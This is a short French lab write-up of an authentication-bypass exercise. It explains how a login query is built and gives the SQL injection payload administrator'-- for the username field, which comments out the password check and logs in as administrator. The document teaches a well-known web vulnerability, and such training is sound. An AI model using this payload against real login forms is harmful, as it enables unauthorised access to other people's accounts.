# Lab 2 — SQL Injection : contournement de l'authentification

## 1. Notions abordées

- Injection SQL dans un formulaire de connexion.
- Manipulation d'une requête d'authentification.
- Commentaires SQL.
- Contournement de l'authentification.
- Compréhension de la vérification du nom d'utilisateur et du mot de passe.

## 2. Étapes de résolution

**Étape 1 — Identifier le point d'injection**

Accéder à la page de connexion de l'application.

Le formulaire contient généralement deux champs :
- Username
- Password

L'objectif est de modifier la requête SQL utilisée pour vérifier les identifiants.

**Étape 2 — Comprendre la requête**

Une requête d'authentification peut avoir cette structure :

```sql
SELECT * FROM users
WHERE username = 'utilisateur'
AND password = 'mot_de_passe'
```

**Étape 3 — Exploiter l'injection**

Dans le champ Username, saisir :

```sql
administrator'--
```

Le champ Password peut contenir une valeur quelconque.

La requête devient conceptuellement :

```sql
SELECT * FROM users
WHERE username = 'administrator'--'
AND password = '...'
```

Le commentaire SQL neutralise la vérification du mot de passe.

**Étape 4 — Vérifier le résultat**

Soumettre le formulaire.

Si l'injection fonctionne, l'application authentifie l'utilisateur avec le compte `administrator`.

## 3. Conclusion

Ce laboratoire démontre qu'une injection SQL dans un formulaire de connexion peut permettre de contourner la vérification du mot de passe et d'accéder à un compte sans connaître ses identifiants.